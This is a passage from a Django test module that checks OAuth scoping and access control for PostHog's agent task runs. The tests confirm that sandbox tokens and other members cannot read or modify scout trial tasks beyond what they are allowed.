import json
import time
import uuid
import base64
import asyncio
import hashlib
from collections.abc import AsyncGenerator, Iterator
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from decimal import Decimal
from typing import Any, ClassVar, cast
from urllib.parse import quote, urlsplit

import time_machine
from unittest.mock import ANY, AsyncMock, MagicMock, call, patch

from django.conf import settings
from django.core.cache import cache
from django.db import connection
from django.http import StreamingHttpResponse
from django.test import SimpleTestCase, TestCase, override_settings
from django.test.utils import CaptureQueriesContext
from django.utils import timezone as django_timezone
from django.utils.html import escape

import jwt
import responses
import posthoganalytics
from parameterized import parameterized
from prometheus_client import REGISTRY
from rest_framework import status
from rest_framework.exceptions import APIException
from rest_framework.response import Response
from rest_framework.test import APIClient
from rest_framework.views import APIView
from structlog.testing import capture_logs
from temporalio.service import RPCError, RPCStatusCode

from posthog.clickhouse.query_tagging import get_query_tags
from posthog.constants import AvailableFeature
from posthog.models import Integration, Organization, OrganizationMembership, PersonalAPIKey, Team, User
from posthog.models.activity_logging.activity_log import ActivityLog
from posthog.models.oauth import OAuthAccessToken, OAuthApplication, OAuthRefreshToken
from posthog.models.personal_api_key import hash_key_value
from posthog.models.scoping import team_scope
from posthog.models.tag import Tag
from posthog.models.user_integration import UserIntegration
from posthog.models.utils import generate_random_token_personal
from posthog.oauth_provenance import ID_JAG_ORIGIN_HEADER
from posthog.permissions import ID_JAG_CANNOT_WRITE_TASKS
from posthog.ph_client import filter_scout_experiment_capture
from posthog.scopes.catalog import MCP_BUILT_IN_AGENT_SCOPE
from posthog.storage import object_storage
from posthog.storage.object_storage import ObjectStorageError
from posthog.temporal.oauth import (
    ARRAY_APP_CLIENT_ID_DEV,
    ARRAY_APP_CLIENT_ID_US,
    POSTHOG_AI_APP_CLIENT_ID_DEV,
    POSTHOG_DESKTOP_MOBILE_APP_CLIENT_ID_US,
)
from posthog.test.anti_ssrf import mock_anti_ssrf_dns_lookup
from posthog.test.id_jag import id_jag_access_token
from posthog.token_bucket import BucketDecision, BucketUnavailable
from posthog.utils import absolute_uri

from products.posthog_ai.backend.models.assistant import Conversation
from products.slack_app.backend.models import SlackThreadTaskMapping
from products.tasks.backend.access import DesktopAccessResolutionError
from products.tasks.backend.constants import (
    DEFAULT_SANDBOX_WORKING_DIR,
    DEV_STACK_PREVIEW_PORT,
    FINAL_MESSAGE_MAX_CHARS,
    TASK_DESCRIPTION_PREVIEW_LENGTH,
)
from products.tasks.backend.exceptions import SandboxNotFoundError
from products.tasks.backend.facade import (
    access as tasks_access,
    api as tasks_facade,
    contracts as tasks_contracts,
)
from products.tasks.backend.facade.model_listing_testing import serve_gateway_listing
from products.tasks.backend.facade.profiles import (
    ContractCheck,
    GithubResolution,
    NetworkAccess,
    NetworkPolicy,
    SourceKind,
    TaskProfile,
    get_task_profile,
)
from products.tasks.backend.facade.repo_selection import RepoSelectionResult
from products.tasks.backend.facade.run_config import TaskArtifactAdapter, TaskArtifactType
from products.tasks.backend.logic.services.ai_run_defaults import update_team_ai_run_preferences
from products.tasks.backend.logic.services.code_usage_gate import (
    CodeUsageStatus,
    code_access_required_response,
    get_posthog_code_usage,
    usage_limit_response,
)
from products.tasks.backend.logic.services.connection_token import (
    create_codex_subscription_run_token,
    create_sandbox_event_ingest_token,
    get_sandbox_jwt_public_key,
    reset_sandbox_jwt_key_cache,
)
from products.tasks.backend.logic.services.model_catalogue import GatewayModel
from products.tasks.backend.logic.services.sandbox_pricing import ComputeRateCard
from products.tasks.backend.logic.services.staged_artifacts import (
    RUN_ARTIFACT_TTL_DAYS,
    build_task_artifact_entry,
    cache_task_staged_artifact,
    get_task_staged_artifacts,
)
from products.tasks.backend.logic.services.task_usage import TaskTokenUsageUnavailable, TaskUsage
from products.tasks.backend.logic.services.workflow_dispatch import materialize_due_scheduled_task_runs
from products.tasks.backend.logic.stream.redis_stream import (
    TaskRunRedisStream,
    TaskRunStreamEntryOrKeepalive,
    get_task_run_stream_completed_key,
    get_task_run_stream_generation,
    get_task_run_stream_key,
    get_task_run_stream_watched_key,
    reset_task_run_stream,
)
from products.tasks.backend.models import (
    ENDED_BY_STALE_SWEEP_STATE_KEY,
    Channel,
    ChannelMembership,
    SandboxCustomImage,
    SandboxEnvironment,
    SandboxSession,
    Task,
    TaskArtifact,
    TaskClient,
    TaskClientProvenance,
    TaskPin,
    TaskRun,
    TaskSearchDocument,
    TaskSession,
    TaskThreadMessage,
    TaskThreadMessageMention,
    TaskWorkflowDispatch,
)
from products.tasks.backend.presentation.serializers import (
    TASK_RUN_ARTIFACT_MAX_SIZE_BYTES,
    TASK_RUN_PDF_ARTIFACT_MAX_SIZE_BYTES,
    TaskRunLivingArtifactChartRequestSerializer,
    TaskSerializer,
)
from products.tasks.backend.presentation.views import api as views_api
from products.tasks.backend.redis import get_tasks_cache, get_tasks_stream_redis_sync
from products.tasks.backend.state_accessors import TASK_OWNERSHIP_VERSION_STATE_KEY
from products.tasks.backend.temporal.process_task.utils import get_cached_github_user_token

from ee.billing.quota_limiting import QuotaResource

SLACK_PROFILE = get_task_profile("slack")

BUSINESS_KNOWLEDGE = get_task_profile("business_knowledge")

# The catalog gates no model behind a rollout flag now, so the write paths that re-check
# entitlement are exercised with a stand-in rather than with whichever model is mid-rollout.
GATED_MODEL_FLAG = "tasks-test-model-gate"

TASK_ANALYTICS_QUERY: dict[str, Any] = {
    "kind": "InsightVizNode",
    "source": {"kind": "TrendsQuery", "series": [{"kind": "EventsNode", "event": "$pageview"}]},
}


def _grant_user_github_access(user: User, *, refresh_ttl_seconds: int = 15897600) -> UserIntegration:
    now = int(time.time())
    return UserIntegration.objects.create(
        user=user,
        kind="github",
        integration_id="12345",
        config={
            "installation_id": "12345",
            "expires_in": 3600,
            "refreshed_at": now,
            "repository_selection": "selected",
            "account": {"type": "User", "name": "octocat"},
            "github_user": {"login": "octocat", "id": 99},
            "user_token_refreshed_at": now,
            "user_access_token_expires_at": now + 28800,
            "user_refresh_token_expires_at": now + refresh_ttl_seconds,
        },
        sensitive_config={
            "access_token": "ghs_install",
            "user_access_token": "gho_access",
            "user_refresh_token": "ghr_refresh",
        },
    )


# Test RSA private key for JWT tests (RS256)
TEST_RSA_PRIVATE_KEY = """-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQDqh94SYMFsvG4C
Co9BSGjtPr2/OxzuNGr41O4+AMkDQRd9pKO49DhTA4VzwnOvrH8y4eI9N8OQne7B
wpdoouSn4DoDAS/b3SUfij/RoFUSyZiTQoWz0H6o2Vuufiz0Hf+BzlZEVnhSQ1ru
vqSf+4l8cWgeMXaFXgdD5kQ8GjvR5uqKxvO2Env1hMJRKeOOEGgCep/0c6SkMUTX
SeC+VjypVg9+8yPxtIpOQ7XKv+7e/PA0ilqehRQh4fo9BAWjUW1+HnbtsjJAjjfv
ngzIjpajuQVyMi7G79v8OvijhLMJjJBh3TdbVIfi+RkVj/H94UUfKWRfJA0eLykA
VvTiFf0nAgMBAAECggEABkLBQWFW2IXBNAm/IEGEF408uH2l/I/mqSTaBUq1EwKq
U17RRg8y77hg2CHBP9fNf3i7NuIltNcaeA6vRwpOK1MXiVv/QJHLO2fP41Mx4jIC
gi/c7NtsfiprQaG5pnykhP0SnXlndd65bzUkpOasmWdXnbK5VL8ZV40uliInJafE
1Eo9qSYCJxHmivU/4AbiBgygOAo1QIiuuUHcx0YGknLrBaMQETuvWJGE3lxVQ30/
EuRyA3r6BwN2T0z47PZBzvCpg/C1KeoYuKSMwMyEXfl+a8NclqdROkVaenmZpvVH
0lAvFDuPrBSDmU4XJbKCEfwfHjRkiWAFaTrKntGQtQKBgQD/ILoK4U9DkJoKTYvY
9lX7dg6wNO8jGLHNufU8tHhU+QnBMH3hBXrAtIKQ1sGs+D5rq/O7o0Balmct9vwb
CQZ1EpPfa83Thsv6Skd7lWK0JF7g2vVk8kT4nY/eqkgZUWgkfdMp+OMg2drYiIE8
u+sRPTCdq4Tv5miRg0OToX2H/QKBgQDrVR2GXm6ZUyFbCy8A0kttXP1YyXqDVq7p
L4kqyUq43hmbjzIRM4YDN3EvgZvVf6eub6L/3HfKvWD/OvEhHovTvHb9jkwZ3FO+
YQllB/ccAWJs/Dw5jLAsX9O+eIe4lfwROib3vYLnDTAmrXD5VL35R5F0MsdRoxk5
lTCq1sYI8wKBgGA9ZjDIgXAJUjJkwkZb1l9/T1clALiKjjf+2AXIRkQ3lXhs5G9H
8+BRt5cPjAvFsTZIrS6xDIufhNiP/NXt96OeGG4FaqVKihOmhYSW+57cwXWs4zjr
Mx1dwnHKZlw2m0R4unlwy60OwUFBbQ8ODER6gqZXl1Qv5G5Px+Qe3Q25AoGAUl+s
wgfz9r9egZvcjBEQTeuq0pVTyP1ipET7YnqrKSK1G/p3sAW09xNFDzfy8DyK2UhC
agUl+VVoym47UTh8AVWK4R4aDUNOHOmifDbZjHf/l96CxjI0yJOSbq2J9FarsOwG
D9nKJE49eIxlayD6jnM6us27bxwEDF/odSRQlXkCgYEAxn9l/5kewWkeEA0Afe1c
Uf+mepHBLw1Pbg5GJYIZPC6e5+wRNvtFjM5J6h5LVhyb7AjKeLBTeohoBKEfUyUO
rl/ql9qDIh5lJFn3uNh7+r7tmG21Zl2pyh+O8GljjZ25mYhdiwl0uqzVZaINe2Wa
vbMnD1ZQKgL8LHgb02cbTsc=
-----END PRIVATE KEY-----"""


# A discuss-report kickoff prompt: the report URL line the web app prepends, then the user's question.
_DISCUSS_PROMPT = (
    "Answer this question about the PostHog Inbox report at "
    "https://us.posthog.com/project/2/inbox/reports/x:\n\nIs this still happening?"
)


OVER_LIMIT = CodeUsageStatus(
    is_rate_limited=True,
    limit_type="burst",
    reset_at="2026-06-09T00:00:00Z",
    is_pro=False,
)


ACP_RUN_DEFAULT = {"runtime_adapter": "claude", "model": "claude-opus-4-8", "reasoning_effort": "high"}


class BaseTaskAPITest(TestCase):
    OVER_LIMIT: ClassVar[CodeUsageStatus] = OVER_LIMIT
    organization: ClassVar[Organization]
    team: ClassVar[Team]
    user: ClassVar[User]
    feature_flag_patcher: MagicMock
    mock_feature_flag: MagicMock
    desktop_access_patcher: Any
    _desktop_access_enabled: bool
    client: APIClient

    @classmethod
    def setUpTestData(cls):
        cls.organization = Organization.objects.create(name="Test Org")
        cls.team = Team.objects.create(organization=cls.organization, name="Test Team")
        cls.user = User.objects.create_user(email="test@example.com", first_name="Test", password="password")
        cls.organization.members.add(cls.user)
        OrganizationMembership.objects.filter(user=cls.user, organization=cls.organization).update(
            level=OrganizationMembership.Level.ADMIN
        )

    def setUp(self):
        self.client = APIClient()
        self.client.force_authenticate(self.user)

        # DRF throttle history lives in the default cache keyed by user pk; without this it
        # accumulates across tests (APIBaseTest clears it in setUp for the same reason).
        cache.clear()

        self.desktop_access_patcher = patch(
            "products.tasks.backend.logic.services.code_usage_gate.get_desktop_access_decision",
            side_effect=lambda *_args, **_kwargs: (
                tasks_access.DesktopAccessDecision.ALLOWED
                if self._desktop_access_enabled
                else tasks_access.DesktopAccessDecision.STARTUP_PLAN
            ),
        )
        self.desktop_access_patcher.start()
        self._posthog_ai_access = tasks_access.PostHogAIAccessDecision.GRANDFATHERED
        for module in ("logic.services.code_usage_gate", "logic.services.warm", "facade.access"):
            posthog_ai_access_patcher = patch(
                f"products.tasks.backend.{module}.get_posthog_ai_access_decision",
                side_effect=lambda *_args, **_kwargs: self._posthog_ai_access,
            )
            posthog_ai_access_patcher.start()
            self.addCleanup(posthog_ai_access_patcher.stop)
        self.set_tasks_feature_flag(True)

    def tearDown(self):
        if hasattr(self, "feature_flag_patcher"):
            self.feature_flag_patcher.stop()
        if hasattr(self, "desktop_access_patcher"):
            self.desktop_access_patcher.stop()
        super().tearDown()

    def _oauth_client(self, client_id: str, *, scope: str = "task:read task:write") -> APIClient:
        application = OAuthApplication.objects.create(
            name="Task API client",
            client_id=client_id,
            client_type=OAuthApplication.CLIENT_PUBLIC,
            authorization_grant_type=OAuthApplication.GRANT_AUTHORIZATION_CODE,
            algorithm="RS256",
            redirect_uris="https://example.com/callback",
            organization=self.organization,
            user=self.user,
        )
        access_token = OAuthAccessToken.objects.create(
            user=self.user,
            application=application,
            token=f"pha_task_{uuid.uuid4().hex}",
            expires=django_timezone.now() + timedelta(hours=1),
            scope=scope,
            scoped_teams=[self.team.id],
        )
        OAuthRefreshToken.objects.create(
            user=self.user,
            application=application,
            token=f"phr_task_{uuid.uuid4().hex}",
            access_token=access_token,
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {access_token.token}")
        return client

    def set_tasks_feature_flag(self, enabled=True):
        self._desktop_access_enabled = enabled
        if hasattr(self, "feature_flag_patcher"):
            self.feature_flag_patcher.stop()

        self.feature_flag_patcher = patch("posthoganalytics.feature_enabled")  # type: ignore[assignment]  # ty: ignore[invalid-assignment]
        self.mock_feature_flag = self.feature_flag_patcher.start()

        def check_flag(flag_name, *_args, **_kwargs):
            if flag_name in {"tasks", "tasks-mcp-agent-run-start"}:
                return enabled
            return False

        self.mock_feature_flag.side_effect = check_flag

    def create_task(
        self,
        title: str = "Test Task",
        created_by: User | None = None,
        runtime: Task.Runtime = Task.Runtime.ACP,
        description: str = "Test Description",
    ) -> Task:
        return Task.objects.create(
            team=self.team,
            created_by=created_by or self.user,
            title=title,
            description=description,
            origin_product=Task.OriginProduct.USER_CREATED,
            runtime=runtime,
        )

    def create_organization_user(self, email_prefix: str = "other") -> User:
        user = User.objects.create_user(
            email=f"{email_prefix}-{uuid.uuid4()}@example.com",
            first_name="Other",
            password="password",
        )
        self.organization.members.add(user)
        return user

    def _sandbox_oauth_client(
        self,
        task_id: uuid.UUID,
        *,
        client_id: str = ARRAY_APP_CLIENT_ID_DEV,
        bound: bool = True,
        internal_scope: bool = False,
        scopes: str | None = None,
    ) -> APIClient:
        application = OAuthApplication.objects.create(
            name="Task artifact uploader",
            client_id=client_id,
            client_type=OAuthApplication.CLIENT_PUBLIC,
            authorization_grant_type=OAuthApplication.GRANT_AUTHORIZATION_CODE,
            algorithm="RS256",
            redirect_uris="https://example.com/callback",
            organization=self.organization,
            user=self.user,
        )
        access_token = OAuthAccessToken.objects.create(
            user=self.user,
            application=application,
            token=f"pha_task_agent_{uuid.uuid4().hex}",
            expires=django_timezone.now() + timedelta(hours=1),
            scope=scopes
            if scopes is not None
            else f"task:read task:write{' internal_run:read' if internal_scope else ''}",
            scoped_teams=[self.team.id],
            sandbox_task_id=task_id if bound else None,
        )
        if bound:
            run = TaskRun.objects.filter(task_id=task_id).order_by("-created_at").first()
            if run is not None:
                run.state = {**(run.state or {}), "sandbox_oauth_token_ids": [str(access_token.id)]}
                run.save(update_fields=["state"])
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {access_token.token}")
        return client


class TestBuiltInAgentTaskAccess(BaseTaskAPITest):
    def _built_in_agent_client(self) -> APIClient:
        application = OAuthApplication.objects.create(
            name="Built-in agent sandbox",
            client_type=OAuthApplication.CLIENT_CONFIDENTIAL,
            authorization_grant_type=OAuthApplication.GRANT_AUTHORIZATION_CODE,
            redirect_uris="https://example.com/callback",
            algorithm="RS256",
            organization=self.organization,
            user=self.user,
        )
        access_token = OAuthAccessToken.objects.create(
            user=self.user,
            application=application,
            token=f"pha_task_agent_{uuid.uuid4().hex}",
            expires=django_timezone.now() + timedelta(hours=1),
            scope=f"task:read task:write {MCP_BUILT_IN_AGENT_SCOPE}",
            scoped_teams=[self.team.id],
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {access_token.token}")
        return client

    def test_can_read_and_create_tasks(self) -> None:
        self.create_task()
        client = self._built_in_agent_client()

        assert client.get("/api/projects/@current/tasks/").status_code == status.HTTP_200_OK
        response = client.post(
            "/api/projects/@current/tasks/",
            {"title": "Child task", "description": "Follow-up work"},
            format="json",
        )
        assert response.status_code == status.HTTP_201_CREATED
        assert Task.objects.filter(title="Child task").exists()


class TestScoutTrialTaskVisibility(BaseTaskAPITest):
    def test_customer_can_follow_the_first_report_investigation(self) -> None:
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="First investigation",
            origin_product=Task.OriginProduct.SIGNALS_SCOUT,
            origin_key="first-report",
        )
        run = TaskRun.objects.create(team=self.team, task=task)
        base = f"/api/projects/{self.team.id}/tasks"
        assert self.client.get(f"{base}/{task.id}/").status_code == 200
        assert self.client.get(f"{base}/{task.id}/runs/{run.id}/").status_code == 200
        response = self.client.get(f"{base}/")
        assert response.status_code == 200
        assert str(task.id) in {row["id"] for row in response.json()["results"]}

    def setUp(self) -> None:
        super().setUp()
        self.ordinary_task = self.create_task()
        self.trial_tasks = [
            Task.objects.create(
                team=self.team,
                created_by=self.user,
                title="Saved scout result",
                description="Inspect recent activity",
                origin_product=Task.OriginProduct.SIGNALS_SCOUT,
                origin_key=f"scout-trial:{uuid.uuid4()}",
                repository=f"example/scout-{index}",
            )
            for index in range(2)
        ]
        self.trial_runs = [TaskRun.objects.create(team=self.team, task=task) for task in self.trial_tasks]
        for task in self.trial_tasks:
            TaskPin.objects.create(user=self.user, task=task)
            TaskSearchDocument.objects.for_team(self.team.id).create(
                team=self.team,
                task=task,
                kind=TaskSearchDocument.Kind.TASK,
                source_key=str(task.id),
                title=task.title,
                search_text="saved scout result",
            )

    @parameterized.expand(
        [("run", "cloud"), ("warm", "cloud"), ("runs", "local"), ("runs", "cloud"), ("resume_in_cloud", "cloud")]
    )
    def test_operator_cannot_start_ordinary_runs_for_a_trial_task(self, action: str, environment: str) -> None:
        task, run = self.trial_tasks[0], self.trial_runs[0]
        run.status = TaskRun.Status.COMPLETED
        run.save(update_fields=["status"])
        payload = {"resume_from_run_id": str(run.id)} if action == "warm" else {"environment": environment}
        path = f"runs/{run.id}/resume_in_cloud" if action == "resume_in_cloud" else action
        with (
            patch.object(tasks_facade, "run_task") as start,
            patch.object(tasks_facade, "warm_task_resume_sandbox") as warm,
            patch.object(tasks_facade, "bootstrap_task_run") as bootstrap,
            patch.object(tasks_facade, "resume_task_run_in_cloud") as resume,
        ):
            response = self.client.post(f"/api/projects/@current/tasks/{task.id}/{path}/", payload, format="json")

        assert response.status_code == status.HTTP_400_BAD_REQUEST, response.json()
        assert response.json()["detail"] == (
            "Scout comparison tasks cannot start another run. Start a new comparison instead."
        )
        start.assert_not_called()
        warm.assert_not_called()
        bootstrap.assert_not_called()
        resume.assert_not_called()
        run.refresh_from_db()
        assert run.status == TaskRun.Status.COMPLETED
        assert list(task.runs.values_list("id", flat=True)) == [run.id]

    def _trial_log_client(
        self,
        *,
        bound: bool = True,
        client_id: str = ARRAY_APP_CLIENT_ID_DEV,
        scopes: str = "task:read internal_run:read scout_experiment_internal:read",
    ) -> APIClient:
        task = self.trial_tasks[0]
        return self._sandbox_oauth_client(
            task.id,
            bound=bound,
            client_id=client_id,
            scopes=scopes,
        )

    @parameterized.expand([("trial", "scout_experiment_internal:read"), ("assessment", "internal_run:write")])
    def test_trial_can_append_own_log_without_general_task_write_access(self, _name: str, runtime_scope: str) -> None:
        task, run = self.trial_tasks[0], self.trial_runs[0]
        if runtime_scope == "internal_run:write":
            task.origin_product = Task.OriginProduct.SIGNAL_REPORT
            task.origin_key = "monitoring-assessment:synthetic"
            task.save(update_fields=["origin_product", "origin_key"])
        client = self._trial_log_client(scopes=f"task:read internal_run:read {runtime_scope}")
        base = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/"
        entry = {"type": "info", "message": "Synthetic scout inspected recent activity"}
        log_objects: dict[str, str] = {}

        with (
            patch("products.tasks.backend.models.TaskRun.heartbeat_workflow"),
            patch.object(object_storage, "read", side_effect=lambda key, **_kwargs: log_objects.get(key)),
            patch.object(
                object_storage,
                "append",
                side_effect=lambda key, content, **_kwargs: log_objects.__setitem__(key, content.decode()),
            ),
            patch.object(object_storage, "tag"),
        ):
            response = client.post(f"{base}append_log/", {"entries": [entry]}, format="json")
            logs = client.get(f"{base}session_logs/")
        assert response.status_code == status.HTTP_200_OK, response.json()
        assert logs.status_code == status.HTTP_200_OK
        assert logs.json()[0]["message"] == entry["message"]
        usage = {"input_tokens": 12, "output_tokens": 4}
        retry = {"classification": "upstream_rate_limited", "attempt": 1, "delay_ms": 15_000}
        response = client.patch(
            base,
            {
                "status": "in_progress",
                "state": {
                    "token_usage": usage,
                    "budget_guard": {},
                    "benjamin_version": "test",
                    "agent_version": "test-agent",
                    "upstream_turn_retry": retry,
                },
            },
            format="json",
        )
        assert response.status_code == status.HTTP_200_OK, response.json()
        run.refresh_from_db()
        assert run.state is not None
        assert run.state["token_usage"] == usage
        assert run.state["agent_version"] == "test-agent"
        assert run.state["upstream_turn_retry"] == retry
        response = client.patch(
            f"{base}set_summary/",
            {"summary": "Reviewed recent exports", "tags": ["synthetic-trial-tag"]},
            format="json",
        )
        assert response.status_code == status.HTTP_200_OK, response.json()
        assert response.json()["task_summary"] == "Reviewed recent exports"
        run.refresh_from_db()
        assert run.state is not None and run.state["task_summary"] == "Reviewed recent exports"
        assert run.state["task_tags"] == ["synthetic-trial-tag"]
        assert not Tag.objects.filter(team=self.team, name="synthetic-trial-tag").exists()
        assert client.post(f"{base}cancel/", {}, format="json").status_code == status.HTTP_403_FORBIDDEN
        assert (
            client.post("/api/projects/@current/tasks/", {"title": "Child task"}, format="json").status_code
            == status.HTTP_403_FORBIDDEN
        )
        with patch.object(tasks_facade, "signal_workflow_completion") as signal_completion:
            response = client.patch(
                base,
                {
                    "status": "failed",
                    "error_message": "Synthetic failure",
                    "error_type": "agent_declined",
                    "output": {"final_message": "Synthetic report"},
                    "state": {"agent_version": "test-agent"},
                },
                format="json",
            )
        assert response.status_code == status.HTTP_200_OK, response.json()
        signal_completion.assert_called_once_with(run.id, TaskRun.Status.FAILED, "Synthetic failure", "agent_declined")
        run.refresh_from_db()
        assert run.status == TaskRun.Status.FAILED
        assert run.error_message == "Synthetic failure"
        assert run.output is not None
        assert run.output["final_message"] == "Synthetic report"
        assert run.completed_at is not None
        assert run.state is not None
        assert run.state["agent_version"] == "test-agent"
        assert run.state["token_usage"] == usage

    @parameterized.expand(
        [
            ("model", {"state": {"model": "other"}}),
            ("effort", {"state": {"reasoning_effort": "low"}}),
            ("other_state", {"state": {"custom_key": "value"}}),
            ("mixed_state", {"status": "failed", "state": {"agent_version": "test-agent", "model": "other"}}),
            ("state_type", {"status": "failed", "state": ["agent_version"]}),
            ("state_null", {"status": "failed", "state": None}),
            ("remove", {"state_remove_keys": ["model"]}),
            ("branch", {"branch": "other"}),
            ("output", {"output": {"url": "https://example.com"}}),
            ("report_with_other_output", {"status": "completed", "output": {"final_message": "x", "url": "x"}}),
            ("report_without_terminal_status", {"output": {"final_message": "x"}}),
            (
                "report_too_long",
                {"status": "completed", "output": {"final_message": "x" * (FINAL_MESSAGE_MAX_CHARS + 1)}},
            ),
            ("error_type_without_failure", {"status": "completed", "error_type": "agent_declined"}),
            ("status_type", {"status": {"value": "failed"}}),
        ]
    )
    def test_trial_cannot_patch_non_lifecycle_fields(self, _name: str, payload: dict[str, object]) -> None:
        task, run = self.trial_tasks[0], self.trial_runs[0]
        client = self._trial_log_client()
        run.refresh_from_db()
        original_state = run.state
        original_status = run.status
        response = client.patch(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/", payload, format="json")
        assert response.status_code == status.HTTP_403_FORBIDDEN
        run.refresh_from_db()
        assert run.state == original_state
        assert run.status == original_status

        runtime_client = self._trial_log_client(
            client_id=ARRAY_APP_CLIENT_ID_US, scopes="task:read internal_run:read internal_run:write"
        )
        run.refresh_from_db()
        original_state = run.state
        response = runtime_client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/", payload, format="json"
        )
        assert response.status_code == status.HTTP_403_FORBIDDEN
        run.refresh_from_db()
        assert run.state == original_state
        assert run.status == original_status

    @parameterized.expand(
        [
            ("unbound",),
            ("sibling_task",),
            ("other_run",),
            ("unregistered_token",),
            ("foreign_client",),
            ("gateway_only",),
            ("runtime_unbound",),
            ("runtime_sibling_task",),
            ("runtime_other_run",),
            ("runtime_unregistered_token",),
            ("runtime_foreign_client",),
            ("runtime_gateway_only",),
            ("runtime_mcp_read_only",),
        ]
    )
    def test_trial_log_append_requires_exact_trusted_run(self, case: str) -> None:
        runtime_scope = "internal_run:write" if case.startswith("runtime_") else "scout_experiment_internal:read"
        case = case.removeprefix("runtime_")
        task, run = self.trial_tasks[0], self.trial_runs[0]
        client = self._trial_log_client(
            bound=case != "unbound",
            client_id="synthetic-foreign-client" if case == "foreign_client" else ARRAY_APP_CLIENT_ID_DEV,
            scopes=(
                "task:read internal_run:read signal_scout_internal:read"
                if case == "mcp_read_only"
                else f"llm_gateway:read internal_run:read {runtime_scope}"
                if case == "gateway_only"
                else f"task:read internal_run:read {runtime_scope}"
            ),
        )
        if case == "sibling_task":
            task, run = self.trial_tasks[1], self.trial_runs[1]
        elif case == "other_run":
            run = TaskRun.objects.create(task=task, team=self.team)
        elif case == "unregistered_token":
            run.state = {"sandbox_oauth_token_ids": [str(uuid.uuid4())]}
            run.save(update_fields=["state"])

        run.refresh_from_db()
        original_state = run.state
        original_status = run.status
        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {"entries": [{"type": "info", "message": "Synthetic log entry"}]},
            format="json",
        )
        assert response.status_code == status.HTTP_403_FORBIDDEN
        response = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "failed", "error_message": "Synthetic failure", "state": {"agent_version": "test-agent"}},
            format="json",
        )
        assert response.status_code == status.HTTP_403_FORBIDDEN
        response = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"resolved": True, "reasoning": "Untrusted result", "evidence_refs": []}},
            format="json",
        )
        assert response.status_code == status.HTTP_403_FORBIDDEN
        run.refresh_from_db()
        assert run.state == original_state
        assert run.status == original_status
        response = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            {"summary": "Synthetic summary"},
            format="json",
        )
        assert response.status_code == status.HTTP_403_FORBIDDEN

    @parameterized.expand([("ordinary", False, True), ("trial", True, True), ("legacy", False, False)])
    def test_sandbox_discovery_and_direct_access_exclude_other_trials(
        self, _name: str, is_trial: bool, bound: bool
    ) -> None:
        own_task = self.trial_tasks[0] if is_trial else self.ordinary_task
        client = self._sandbox_oauth_client(own_task.id, bound=bound, internal_scope=True)
        visible_trial_ids = {str(own_task.id)} if is_trial else set()
        all_trial_ids = {str(task.id) for task in self.trial_tasks}
        base = "/api/projects/@current/tasks/"

        response = client.get(base)
        assert response.status_code == status.HTTP_200_OK
        assert {row["id"] for row in response.json()["results"]} & all_trial_ids == visible_trial_ids
        response = client.get(f"{base}search/?q=saved")
        assert response.status_code == status.HTTP_200_OK
        assert {row["task_id"] for row in response.json()} == visible_trial_ids
        response = client.post(f"{base}summaries/", {"ids": list(all_trial_ids)}, format="json")
        assert response.status_code == status.HTTP_200_OK
        assert {row["id"] for row in response.json()["results"]} == visible_trial_ids
        response = client.get(f"{base}pinned/")
        assert response.status_code == status.HTTP_200_OK
        assert set(response.json()["task_ids"]) == visible_trial_ids
        response = client.get(f"{base}repositories/")
        assert response.status_code == status.HTTP_200_OK
        assert response.json()["repositories"] == ([own_task.repository] if is_trial else [])

        sibling, sibling_run = self.trial_tasks[1], self.trial_runs[1]
        for path in (
            f"{base}{sibling.id}/",
            f"{base}{sibling.id}/runs/",
            f"{base}{sibling.id}/runs/{sibling_run.id}/",
            f"{base}{sibling.id}/runs/{sibling_run.id}/logs/",
            f"{base}{sibling.id}/runs/{sibling_run.id}/session_logs/",
            f"{base}{sibling.id}/runs/{sibling_run.id}/living_artifacts/",
        ):
            with self.subTest(path=path):
                assert client.get(path).status_code == status.HTTP_404_NOT_FOUND

        own_response = client.get(f"{base}{own_task.id}/")
        assert own_response.status_code == status.HTTP_200_OK
        assert own_response.json()["origin_key"] is None

    @parameterized.expand([("session", False), ("api_key", False), ("shared_channel", True)])
    def test_other_member_cannot_discover_read_or_control_trials(self, auth: str, shared_channel: bool) -> None:
        member = self.create_organization_user("trial-reader")
        client = APIClient()
        if auth == "api_key":
            key = generate_random_token_personal()
            PersonalAPIKey.objects.create(
                label="Trial reader", user=member, secure_value=hash_key_value(key), scopes=["task:read", "task:write"]
            )
            client.credentials(HTTP_AUTHORIZATION=f"Bearer {key}")
        else:
            client.force_login(member)
        if shared_channel:
            channel = Channel.objects.for_team(self.team.id).create(
                team=self.team, name="Trial review", created_by=self.user, channel_type=Channel.ChannelType.PUBLIC
            )
            Task.objects.filter(id__in=[task.id for task in self.trial_tasks]).update(channel=channel)
        for task in self.trial_tasks:
            TaskPin.objects.create(user=member, task=task)

        base = f"/api/projects/{self.team.id}/tasks/"
        trial_ids = {str(task.id) for task in self.trial_tasks}
        for path in (base, f"{base}?all_team_tasks=true&ph_debug=true"):
            response = client.get(path)
            assert response.status_code == status.HTTP_200_OK
            assert not trial_ids.intersection(row["id"] for row in response.json()["results"])
        response = client.get(f"{base}search/?q=saved")
        assert response.status_code == status.HTTP_200_OK
        assert response.json() == []
        response = client.post(f"{base}summaries/", {"ids": list(trial_ids)}, format="json")
        assert response.status_code == status.HTTP_200_OK
        assert response.json()["results"] == []
        assert client.get(f"{base}pinned/").json()["task_ids"] == []
        assert client.get(f"{base}repositories/").json()["repositories"] == []

        task, run = self.trial_tasks[0], self.trial_runs[0]
        detail = f"{base}{task.id}/"
        run_detail = f"{detail}runs/{run.id}/"
        with patch.object(object_storage, "read") as read, patch.object(object_storage, "get_presigned_url") as presign:
            for path in (
                detail,
                f"{detail}?ph_debug=true",
